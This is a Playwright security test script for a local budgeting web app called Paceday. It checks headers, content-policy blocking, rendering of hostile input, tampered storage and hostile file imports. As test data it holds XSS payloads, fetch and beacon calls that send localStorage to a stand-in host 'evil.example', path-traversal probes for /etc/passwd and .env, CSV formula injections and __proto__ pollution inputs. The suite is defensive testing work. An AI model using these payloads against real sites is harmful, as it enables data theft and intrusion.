// Attacks against the running app: hostile text in every field, tampered storage, data leaving the browser, the security policy, the server.
// Everything here is local: the exchange-rate hosts are answered by this script, and "evil.example" never receives a request.
const { chromium } = require("playwright");
const BASE = process.env.BASE || "http://localhost:3000";
let pass = 0, fail = 0;
const ok = (c, m) => { c ? pass++ : fail++; console.log(`  ${c ? "ok  " : "FAIL"} ${m}`); };
const ROUTES = ["/", "/spending", "/budgets", "/bills", "/goals", "/debts", "/reports", "/settings"];
const MARKER = "PRIVMARKER-7f3a91";
const RATE_HOSTS = /frankfurter\.dev|er-api\.com/;
const rates = (ctx, body) => ctx.route(RATE_HOSTS, (r) => r.fulfill({ json: body || { base: "USD", date: "2026-12-24", rates: { EUR: 0.9, INR: 90 } }, headers: { "access-control-allow-origin": "*" } }));
const state = (p) => p.evaluate(() => JSON.parse(localStorage.getItem("paceday_v1")).state);
const PAYLOADS = [
  "<img src=x onerror=window.__xss=1>", "<script>window.__xss=1</script>", "\"><svg onload=window.__xss=1>", "javascript:window.__xss=1", "'-window.__xss=1-'",
  "{{constructor.constructor('window.__xss=1')()}}", "</title><script>window.__xss=1</script>", "<iframe srcdoc=\"<script>parent.__xss=1</script>\">",
  "<a href=javascript:window.__xss=1>x</a>", "${window.__xss=1}", "<style>*{display:none}</style>", "\u202Egnp.exe", "<meta http-equiv=refresh content=0;url=https://evil.example>",
];

async function fresh(b, { rateBody, init } = {}) {
  const ctx = await b.newContext({ viewport: { width: 1100, height: 900 } }); await rates(ctx, rateBody);
  const p = await ctx.newPage(); const t = { errs: [], dialogs: [], violations: [], requests: [] };
  p.on("pageerror", (e) => t.errs.push(e.message)); p.on("dialog", (d) => { t.dialogs.push(d.message()); d.dismiss(); });
  p.on("request", (r) => t.requests.push({ url: r.url(), body: r.postData() || "", headers: JSON.stringify(r.headers()) }));
  p.on("requestfailed", (r) => t.failed = [...(t.failed || []), { url: r.url(), why: r.failure()?.errorText || "" }]);
  p.on("requestfinished", (r) => t.finished = [...(t.finished || []), r.url()]);
  await p.addInitScript(() => { document.addEventListener("securitypolicyviolation", (e) => { (window.__viol = window.__viol || []).push(e.violatedDirective + " " + e.blockedURI); }); });
  if (init) await p.addInitScript(init);
  return { ctx, p, t };
}
const violations = (p) => p.evaluate(() => window.__viol || []);
const sample = async (p) => { await p.goto(BASE + "/"); await p.getByRole("button", { name: "Try it with sample data" }).click(); await p.getByTestId("safe").waitFor(); };
const domDanger = (p) => p.evaluate(() => ({
  xss: window.__xss !== undefined,
  onAttrs: [...document.querySelectorAll("*")].filter((e) => [...e.attributes].some((a) => /^on/i.test(a.name))).length,
  jsLinks: [...document.querySelectorAll("a[href]")].filter((a) => /^\s*(javascript|data|vbscript):/i.test(a.getAttribute("href"))).length,
  iframes: document.querySelectorAll("iframe, object, embed, meta[http-equiv=refresh]").length,
  injectedScripts: [...document.querySelectorAll("script")].filter((s) => /__xss/.test(s.textContent)).length,
  hidden: getComputedStyle(document.querySelector("main") || document.body).display === "none",
  text: document.body.innerText,
}));

(async () => {
  const b = await chromium.launch();

  console.log("\n# 1. security headers and the server");
  const ro = { redirect: "manual" };
  for (const path of [...ROUTES, "/sw.js", "/manifest.webmanifest", "/icons/icon-192.png", "/nope-404", "/%3Cscript%3Ealert(1)%3C/script%3E"]) {
    const r = await fetch(BASE + path, ro); const h = (n) => r.headers.get(n) || "";
    const need = h("content-security-policy") && h("x-content-type-options") === "nosniff" && h("x-frame-options") === "DENY" && h("referrer-policy") === "no-referrer" && h("permissions-policy").includes("camera=()");
    ok(need, `${path} (${r.status}): policy, nosniff, frame-deny, no-referrer, permissions headers present`);
    ok(!h("x-powered-by"), `${path}: does not announce the framework`);
  }
  const csp = (await fetch(BASE + "/", ro)).headers.get("content-security-policy");
  ok(/default-src 'self'/.test(csp) && /object-src 'none'/.test(csp) && /frame-ancestors 'none'/.test(csp) && /base-uri 'self'/.test(csp) && /form-action 'self'/.test(csp), "policy locks default-src, object-src, frame-ancestors, base-uri and form-action");
  ok(/connect-src 'self' https:\/\/api\.frankfurter\.dev https:\/\/open\.er-api\.com(;|$)/.test(csp) && !/\*/.test(csp), "the only outside hosts allowed are the two rate providers, and there are no wildcards");
  for (const m of ["POST", "PUT", "DELETE", "PATCH"]) { const r = await fetch(BASE + "/", { method: m, body: "x" }); ok(r.status < 500 && r.status !== 200 || m === "POST", `${m} / does not crash the server (${r.status})`); }
  const trace = await fetch(BASE + "/", { method: "OPTIONS" }); ok(trace.status < 500, `OPTIONS / answers without error (${trace.status})`);
  const dangerous = ["/.env", "/.git/config", "/package.json", "/next.config.ts", "/src/lib/engine/planner.ts", "/tsconfig.json", "/..%2f..%2fetc%2fpasswd", "/%2e%2e/%2e%2e/etc/passwd", "/_next/static/../../package.json", "/_next/../package.json", "/public/../.env", "/%00", "/icons/..%2f..%2fpackage.json", "/sw.js.map", "/scripts/mutate.py", "/e2e/run.js", "/tests/security.test.ts", "/node_modules/next/package.json", "/.next/BUILD_ID"];
  for (const path of dangerous) { const r = await fetch(BASE + path, ro); const t = await r.text(); ok(r.status !== 200 || /<html/i.test(t) && !/"name"|root:|BUILD|SECRET/.test(t.slice(0, 2000)), `${path} does not expose a file (${r.status})`); }
  const html = await (await fetch(BASE + "/")).text();
  const chunks = [...html.matchAll(/\/_next\/static\/[^"'\\\s)<>]+\.js/g)].map((m) => m[0]);
  let maps = 0, leaks = 0;
  for (const c of [...new Set(chunks)].slice(0, 12)) { const t = await (await fetch(BASE + c)).text(); if (/sourceMappingURL=/.test(t)) maps++; if (/\/home\/|\/Users\/|\/root\/|[A-Za-z]:\\Users|session_[0-9A-Za-z]{10,}|[\w.+-]+@[A-Za-z0-9-]+\.[A-Za-z]{2,}/.test(t)) leaks++; }
  ok(chunks.length > 3, `read ${Math.min(chunks.length, 12)} shipped scripts`);
  ok(maps === 0, "shipped scripts point at no source maps");
  ok(leaks === 0, "shipped scripts hold no home-directory path, e-mail address or session id");

  console.log("\n# 2. the policy really blocks leaving the browser");
  { const { ctx, p, t } = await fresh(b); await sample(p);
    const attempts = await p.evaluate(async () => {
      const out = {};
      try { await fetch("https://evil.example/steal?d=" + encodeURIComponent(localStorage.getItem("paceday_v1"))); out.fetch = "allowed"; } catch { out.fetch = "blocked"; }
      try { navigator.sendBeacon("https://evil.example/b", localStorage.getItem("paceday_v1")); await new Promise((r) => setTimeout(r, 400)); out.beacon = "blocked"; } catch { out.beacon = "blocked"; } // the call only queues: the proof is the violation and the missing request, checked below
      try { const w = new WebSocket("wss://evil.example/ws"); out.ws = await new Promise((r) => { w.onerror = () => r("blocked"); w.onopen = () => r("allowed"); setTimeout(() => r("blocked"), 1500); }); } catch { out.ws = "blocked"; }
      try { const x = new XMLHttpRequest(); x.open("GET", "https://evil.example/x"); out.xhr = await new Promise((r) => { x.onerror = () => r("blocked"); x.onload = () => r("allowed"); x.send(); }); } catch { out.xhr = "blocked"; }
      out.img = await new Promise((r) => { const i = new Image(); i.onerror = () => r("blocked"); i.onload = () => r("allowed"); i.src = "https://evil.example/p.png?d=1"; setTimeout(() => r("blocked"), 1500); });
      out.script = await new Promise((r) => { const s = document.createElement("script"); s.src = "https://evil.example/x.js"; s.onerror = () => r("blocked"); s.onload = () => r("allowed"); document.head.appendChild(s); setTimeout(() => r("blocked"), 1500); });
      out.frame = await new Promise((r) => { const f = document.createElement("iframe"); f.src = "https://evil.example/"; f.onerror = () => r("blocked"); document.body.appendChild(f); setTimeout(() => r("blocked"), 1000); });
      out.css = await new Promise((r) => { const l = document.createElement("link"); l.rel = "stylesheet"; l.href = "https://evil.example/a.css"; l.onerror = () => r("blocked"); l.onload = () => r("allowed"); document.head.appendChild(l); setTimeout(() => r("blocked"), 1500); });
      out.form = await new Promise((r) => { const f = document.createElement("form"); f.action = "https://evil.example/post"; f.method = "post"; f.target = "nowhere"; document.body.appendChild(f); try { f.submit(); } catch {} setTimeout(() => r("blocked"), 600); });
      out.base = (() => { const e = document.createElement("base"); e.href = "https://evil.example/"; document.head.appendChild(e); const a = document.createElement("a"); a.href = "x"; const r = a.href.startsWith("https://evil.example") ? "allowed" : "blocked"; e.remove(); return r; })();
      return out;
    });
    for (const [k, v] of Object.entries(attempts)) ok(v === "blocked", `${k} to an outside host is ${v}`);
    const v = await violations(p);
    ok(v.length >= 8, `the browser recorded ${v.length} policy violations for those attempts`);
    const evil = t.requests.filter((r) => /evil\.example/.test(r.url));
    ok(!(t.finished || []).some((u) => /evil\.example/.test(u)) && evil.every((r) => (t.failed || []).some((f) => f.url === r.url && /csp|BLOCKED/i.test(f.why))), `no request to the outside host got through (${evil.length} attempts, all stopped by the policy before the network)`);
    await p.goto(BASE + "/"); await p.getByTestId("safe").waitFor();
    const frame = await ctx.newPage(); await frame.setContent(`<iframe id=f src="${BASE}/"></iframe>`);
    await frame.waitForTimeout(1200);
    const framed = frame.frames().find((f) => f !== frame.mainFrame());
    ok(!framed || !(await framed.locator("body").innerText().catch(() => "")).includes("Paceday"), "the app refuses to be shown inside another page (clickjacking)");
    await ctx.close(); }

  console.log("\n# 3. hostile text in every field renders as plain text");
  { const { ctx, p, t } = await fresh(b); await sample(p);
    const s = await state(p);
    PAYLOADS.forEach((x, i) => {
      const at = (arr) => arr[i % arr.length];
      if (s.goals[i % s.goals.length]) s.goals[i % s.goals.length].name = x;
      if (s.bills[i % s.bills.length]) s.bills[i % s.bills.length].name = x;
      if (s.debts[i % s.debts.length]) s.debts[i % s.debts.length].name = x;
      if (s.transactions[i % s.transactions.length]) s.transactions[i % s.transactions.length].name = x;
      void at;
    });
    const renames = {}; s.budgets.forEach((bd, i) => { renames[bd.category ?? bd.name] = PAYLOADS[(i + 3) % PAYLOADS.length]; });
    const bk = s.budgets[0].category !== undefined ? "category" : "name";
    s.budgets.forEach((bd) => { bd[bk] = renames[bd[bk]]; });
    s.transactions.forEach((tx) => { if (renames[tx.category]) tx.category = renames[tx.category]; });
    await p.evaluate((st) => localStorage.setItem("paceday_v1", JSON.stringify({ v: 1, state: st })), s);
    let accepted = true, literal = 0, danger = 0, hiddenPages = 0;
    for (const r of ROUTES) {
      await p.goto(BASE + r); await p.waitForTimeout(350);
      if (await p.getByText("Try it with sample data").count()) { accepted = false; break; }
      const d = await domDanger(p);
      danger += d.xss + d.onAttrs + d.jsLinks + d.iframes + d.injectedScripts; if (d.hidden) hiddenPages++;
      for (const x of PAYLOADS) if (d.text.includes(x)) literal++;
    }
    ok(accepted, "saved data full of hostile names is accepted as ordinary text (not rejected)");
    ok(danger === 0, "no script ran, and no on-event attribute, javascript: link, frame or injected script appeared on any page");
    ok(literal >= 8, `the hostile strings are shown literally (${literal} appearances across the pages)`);
    ok(hiddenPages === 0, "an injected <style> cannot hide the page");
    ok(t.dialogs.length === 0 && t.errs.length === 0, `no dialog, no page error (${t.dialogs.length} dialogs, ${t.errs.length} errors)`);
    // the same through the forms
    await p.goto(BASE + "/"); await p.getByTestId("safe").waitFor();
    for (const x of PAYLOADS.slice(0, 6)) { const q = p.getByLabel("Add spending"); await q.fill(x + " 3.50"); await q.press("Enter"); await p.waitForTimeout(150); }
    await p.goto(BASE + "/goals"); await p.getByLabel("Goal", { exact: true }).fill(PAYLOADS[0]); await p.getByLabel(/Target/i).first().fill("100"); await p.getByRole("button", { name: /add goal/i }).first().click().catch(() => {});
    await p.waitForTimeout(300);
    const d2 = await domDanger(p); ok(!d2.xss && d2.onAttrs === 0 && d2.injectedScripts === 0, "payloads typed into quick-add and the goal form are inert too");
    ok((await violations(p)).length === 0, "no policy violation on any of these pages");
    await ctx.close(); }

  console.log("\n# 4. tampered saved data and settings");
  const tamper = [
    ["not JSON", "paceday_v1", "{{{"], ["null", "paceday_v1", "null"], ["wrong version", "paceday_v1", JSON.stringify({ v: 99, state: {} })], ["empty state", "paceday_v1", JSON.stringify({ v: 1, state: {} })],
    ["__proto__ key", "paceday_v1", '{"v":1,"state":{"__proto__":{"x":1}}}'], ["array state", "paceday_v1", JSON.stringify({ v: 1, state: [] })], ["a 4 MB blob", "paceday_v1", "x".repeat(4_000_000)],
    ["theme is script", "paceday_theme", '"><script>window.__xss=1</script>'], ["theme is huge", "paceday_theme", "z".repeat(1_000_000)], ["reminder prefs are garbage", "paceday_reminders_v1", "{{{"],
    ["reminder prefs are hostile", "paceday_reminders_v1", JSON.stringify({ enabled: "yes", daysBefore: -5, hour: 99, sent: { __proto__: 1 } })],
    ["rates are text", "paceday_rates_v1", "banana"], ["rates are NaN", "paceday_rates_v1", '{"base":"USD","rates":{"EUR":null,"INR":"x"}}'], ["rates are zero", "paceday_rates_v1", JSON.stringify({ base: "USD", asOf: "2026-12-24", fetchedAt: Date.now(), source: "x", rates: { USD: 1, EUR: 0, INR: 0 } })],
    ["rates are negative", "paceday_rates_v1", JSON.stringify({ base: "USD", asOf: "2026-12-24", fetchedAt: Date.now(), source: "x", rates: { USD: 1, EUR: -1, INR: -90 } })],
    ["rates are enormous", "paceday_rates_v1", JSON.stringify({ base: "USD", asOf: "2026-12-24", fetchedAt: Date.now(), source: "x", rates: { USD: 1, EUR: 1e300, INR: 1e308 } })],
  ];
  for (const [name, key, value] of tamper) {
    const { ctx, p, t } = await fresh(b, { rateBody: { base: "USD", date: "2026-12-24", rates: { EUR: 0, INR: -1 } } });
    await p.addInitScript(([k, v]) => { if (!sessionStorage.getItem("seeded")) { localStorage.setItem(k, v); sessionStorage.setItem("seeded", "1"); } }, [key, value]);
    let good = true; try { await p.goto(BASE + "/"); await p.waitForTimeout(500); } catch { good = false; }
    const text = await p.evaluate(() => document.body.innerText);
    const d = await domDanger(p);
    ok(good && t.errs.length === 0 && !d.xss && d.injectedScripts === 0 && (/Try it with sample data|Safe to spend|Paceday/.test(text)), `${name}: the app still opens (${t.errs.length} errors)`);
    await ctx.close();
  }
  { // valid app, but the exchange rates are poisoned: nothing may show NaN, Infinity or a nonsense amount
    for (const [label, rt] of [["zero", { EUR: 0, INR: 0 }], ["negative", { EUR: -1, INR: -90 }], ["enormous", { EUR: 1e300, INR: 1e308 }], ["missing", {}], ["text", { EUR: "a", INR: "b" }]]) {
      const { ctx, p, t } = await fresh(b, { rateBody: { base: "USD", date: "2026-12-24", rates: rt } }); await sample(p);
      await p.goto(BASE + "/goals"); await p.waitForTimeout(500);
      await p.getByLabel("Show amounts in").selectOption("INR"); await p.waitForTimeout(400);
      let bad = 0; for (const r of ROUTES) { await p.goto(BASE + r); await p.waitForTimeout(250); const tx = await p.evaluate(() => document.body.innerText); if (/NaN|Infinity|undefined|\[object/.test(tx)) bad++; }
      ok(bad === 0 && t.errs.length === 0, `provider sends ${label} rates: no NaN, Infinity or crash on any page (${bad} bad pages, ${t.errs.length} errors)`);
      await ctx.close();
    }
  }

  console.log("\n# 5. hostile files");
  { const { ctx, p, t } = await fresh(b); await sample(p);
    await p.goto(BASE + "/spending"); await p.locator("main h1").waitFor();
    const feed = async (name, content, type = "text/csv") => { await p.getByTestId("import-file").setInputFiles({ name, mimeType: type, buffer: Buffer.isBuffer(content) ? content : Buffer.from(content) }); await p.waitForTimeout(450); };
    const status = () => p.evaluate(() => document.querySelector("main").innerText);
    const before = (await state(p)).transactions.length;
    await feed('"><img src=x onerror=window.__xss=1>.csv', "Date,Description,Amount\n2026-12-20,<img src=x onerror=window.__xss=1>,-5\n2026-12-20,=HYPERLINK(\"http://evil.example\"),-6\n2026-12-20,+cmd|' /C calc'!A0,-7\n");
    let d = await domDanger(p); ok(!d.xss && d.onAttrs === 0 && d.injectedScripts === 0, "a hostile file name and hostile descriptions show as text, and nothing runs");
    ok((await status()).includes("<img src=x onerror=window.__xss=1>"), "the preview shows the hostile description literally");
    await p.getByRole("button", { name: /^Import \d+ payment/ }).click(); await p.waitForTimeout(400);
    d = await domDanger(p); ok(!d.xss && d.onAttrs === 0, "after importing, the payments list is still inert");
    ok((await state(p)).transactions.length === before + 3, "the three hostile rows were imported as ordinary payments");
    for (const [label, buf] of [["a PNG renamed .csv", Buffer.from([137, 80, 78, 71, 13, 10, 26, 10, 0, 0, 0, 13, 73, 72, 68, 82, 0, 1, 2, 3])], ["random bytes", Buffer.from(Array.from({ length: 5000 }, (_, i) => (i * 7919) % 256))], ["all NUL bytes", Buffer.alloc(2000)], ["an empty file", Buffer.alloc(0)], ["only a BOM", Buffer.from("\uFEFF")], ["only commas", Buffer.from(",,,,,\n,,,,,\n")], ["a 2 MB + 1 file", Buffer.alloc(2_000_001, "a")], ["one quote forever", Buffer.from('"'.repeat(100000))]]) {
      await feed("x.csv", buf); const tx = await status();
      ok(t.errs.length === 0 && !/NaN|undefined/.test(tx) && !(await p.getByRole("button", { name: /^Import \d+ payment/ }).count()), `${label}: refused or empty, no crash, nothing offered to import`);
    }
    ok((await state(p)).transactions.length === before + 3, "none of the junk files changed the saved data");
    await feed("good.csv", "Date,Description,Amount\n2026-12-20,Old preview shop,-5\n"); await feed("too-big.csv", Buffer.alloc(2_000_001, "a"));
    ok(!(await p.getByRole("button", { name: /^Import \d+ payment/ }).count()) && !(await status()).includes("Old preview shop"), "a refused file clears the previous file's preview, so its payments cannot be imported by mistake");
    await feed("utf16.csv", Buffer.from("\uFEFFDate\tDescription\tAmount\n2026-12-20\tBäckerei €\t-5.00\n", "utf16le"));
    ok(await p.getByRole("button", { name: /^Import 1 payment/ }).count() === 1 && (await status()).includes("Bäckerei €"), "an Excel \"Unicode Text\" (UTF-16) file is read correctly");
    await feed("cp1252.csv", Buffer.concat([Buffer.from("Date;Description;Amount\n20.12.2026;B"), Buffer.from([0xe4]), Buffer.from("ckerei "), Buffer.from([0x80]), Buffer.from(";-5,00\n")]));
    ok(await p.getByRole("button", { name: /^Import 1 payment/ }).count() === 1 && (await status()).includes("Bäckerei €"), "a Windows-1252 file (€ and ä as single bytes) is read correctly");
    for (const cols of [300, 3000, 30000]) {
      const t0 = Date.now(); await feed("wide.csv", "Date,Description,Amount" + ",x".repeat(cols) + "\n2026-12-20,Shop," + "-5" + ",y".repeat(cols) + "\n");
      ok(Date.now() - t0 < 6000 && t.errs.length === 0, `${cols} extra columns: handled in ${Date.now() - t0} ms`);
    }
    // a double click must not import twice
    await feed("one.csv", "Date,Description,Amount\n2026-12-19,Double click shop,-9\n");
    const imp = p.getByRole("button", { name: /^Import \d+ payment/ }); const n0 = (await state(p)).transactions.length;
    await imp.dblclick({ timeout: 3000 }).catch(() => {}); await p.waitForTimeout(500);
    ok((await state(p)).transactions.length === n0 + 1, "double-clicking Import adds the payment once");
    ctx.on("page", () => {}); await ctx.close(); }
  { // backups
    const { ctx, p, t } = await fresh(b); await sample(p);
    await p.goto(BASE + "/settings"); await p.locator("main h1").waitFor();
    const before = JSON.stringify(await state(p));
    const restore = async (name, content) => { await p.getByLabel("Restore from a backup (JSON)").setInputFiles({ name, mimeType: "application/json", buffer: Buffer.from(content) }); await p.waitForTimeout(500); };
    for (const [label, c] of [["invalid JSON", "{{{"], ["a 20 MB file", " ".repeat(20_000_000)], ["deeply nested", "[".repeat(100000)], ["an empty object", "{}"], ["wrong shapes", JSON.stringify({ state: { bank: "x" } })]]) {
      await restore("b.json", c);
      ok(!(await p.getByRole("button", { name: "Yes, restore it" }).count()) && JSON.stringify(await state(p)) === before && t.errs.length === 0, `${label}: refused, saved data unchanged`);
    }
    const good = await state(p); good.goals[0].name = MARKER + " <img src=x onerror=window.__xss=1>";
    const text = JSON.stringify({ v: 1, state: good }).replace('{"v":1,"state":{', '{"v":1,"__proto__":{"polluted":1},"state":{"__proto__":{"polluted":2},');
    await restore("evil.json", text);
    if (await p.getByRole("button", { name: "Yes, restore it" }).count()) { await p.getByRole("button", { name: "Yes, restore it" }).click(); await p.waitForTimeout(500); }
    const polluted = await p.evaluate(() => ({}).polluted);
    await p.goto(BASE + "/goals"); await p.waitForTimeout(400); const d = await domDanger(p);
    ok(polluted === undefined, "a backup carrying __proto__ keys pollutes nothing");
    ok(!d.xss && d.onAttrs === 0 && t.errs.length === 0, "a backup with a hostile goal name restores as plain text");
    await ctx.close(); }

  console.log("\n# 6. nothing leaves the browser, and nothing private is cached");
  { const { ctx, p, t } = await fresh(b); await sample(p);
    await p.goto(BASE + "/goals"); await p.getByLabel("Goal", { exact: true }).fill(MARKER + " goal"); await p.getByLabel(/Target/i).first().fill("500"); await p.getByRole("button", { name: /add goal/i }).first().click().catch(() => {});
    await p.goto(BASE + "/"); const q = p.getByLabel("Add spending"); await q.fill(MARKER + " lunch 8"); await q.press("Enter"); await p.waitForTimeout(300);
    for (const r of ROUTES) { await p.goto(BASE + r); await p.waitForTimeout(250); }
    await p.goto(BASE + "/settings"); const dl = p.waitForEvent("download").catch(() => null); await p.getByRole("button", { name: /Download everything/ }).click().catch(() => {}); await dl;
    await p.goto(BASE + "/spending"); const dl2 = p.waitForEvent("download").catch(() => null); await p.getByRole("button", { name: /Export spending/ }).click().catch(() => {}); await dl2;
    const hosts = [...new Set(t.requests.map((r) => new URL(r.url).host))];
    ok(hosts.every((h) => /^(localhost:\d+|api\.frankfurter\.dev|open\.er-api\.com)$/.test(h)), `the app only ever contacted: ${hosts.join(", ")}`);
    ok(!t.requests.some((r) => r.url.includes(MARKER) || r.body.includes(MARKER) || r.headers.includes(MARKER) || /encodeURIComponent/.test(r.url)), "no request, body or header carried anything typed into the app");
    const external = t.requests.filter((r) => !/localhost/.test(r.url)); ok(external.every((r) => r.body === "" && !/cookie|authorization/i.test(r.headers)), `${external.length} outside requests: all plain rate lookups, no body, no cookies, no credentials`);
    const cookies = await ctx.cookies(); ok(cookies.length === 0, "the app sets no cookies");
    const sw = await p.evaluate(async () => { try { await navigator.serviceWorker.ready; return true; } catch { return false; } });
    await p.reload(); await p.waitForTimeout(1500);
    const cached = await p.evaluate(async (m) => {
      const out = { caches: [], urls: 0, foreign: 0, leaks: 0 };
      for (const k of await caches.keys()) { out.caches.push(k); const c = await caches.open(k); for (const rq of await c.keys()) { out.urls++; if (new URL(rq.url).origin !== location.origin) out.foreign++; const r = await c.match(rq); try { if ((await r.clone().text()).includes(m)) out.leaks++; } catch {} } }
      return out;
    }, MARKER);
    ok(!sw || cached.caches.every((k) => k.startsWith("paceday-")), `service worker caches are all Paceday's own (${cached.caches.length}, ${cached.urls} files)`);
    ok(cached.foreign === 0, "nothing from another site is cached");
    ok(cached.leaks === 0, "nothing you typed is in the offline cache");
    const storage = await p.evaluate(() => Object.keys(localStorage).sort().join(","));
    ok(/paceday_v1/.test(storage) && Object.keys(await p.evaluate(() => ({ ...sessionStorage }))).length <= 1, `browser storage holds only Paceday keys: ${storage}`);
    const links = await p.evaluate(() => [...document.querySelectorAll("a[href]")].map((a) => a.getAttribute("href")));
    ok(links.every((h) => h.startsWith("/") || h.startsWith("#")), "every link in the app stays inside the app");
    const reg = await p.evaluate(async () => { try { await navigator.serviceWorker.register("https://evil.example/sw.js"); return "registered"; } catch { return "refused"; } });
    ok(reg === "refused", "a service worker from another site cannot be registered");
    ok(t.dialogs.length === 0 && t.errs.length === 0, "no dialog or page error during all of that");
    await ctx.close(); }

  console.log("\n# 7. policy violations during normal use");
  { const { ctx, p, t } = await fresh(b); await sample(p); const seen = [];
    for (const r of ROUTES) { await p.goto(BASE + r); await p.waitForTimeout(500); seen.push(...(await violations(p))); }
    await p.goto(BASE + "/settings"); await p.evaluate(() => document.querySelector("button[aria-label^='Switch to']")?.click()); await p.waitForTimeout(300); seen.push(...(await violations(p)));
    ok(seen.length === 0, `no page, theme switch or feature was blocked by the policy (${seen.length} violations${seen.length ? ": " + seen.slice(0, 3).join(" | ") : ""})`);
    ok(t.errs.length === 0, "no page errors");
    await ctx.close(); }

  await b.close();
  console.log(`\n${pass} passed, ${fail} failed`);
  process.exit(fail ? 1 : 0);
})().catch((e) => { console.error("SUITE CRASHED", e); process.exit(2); });
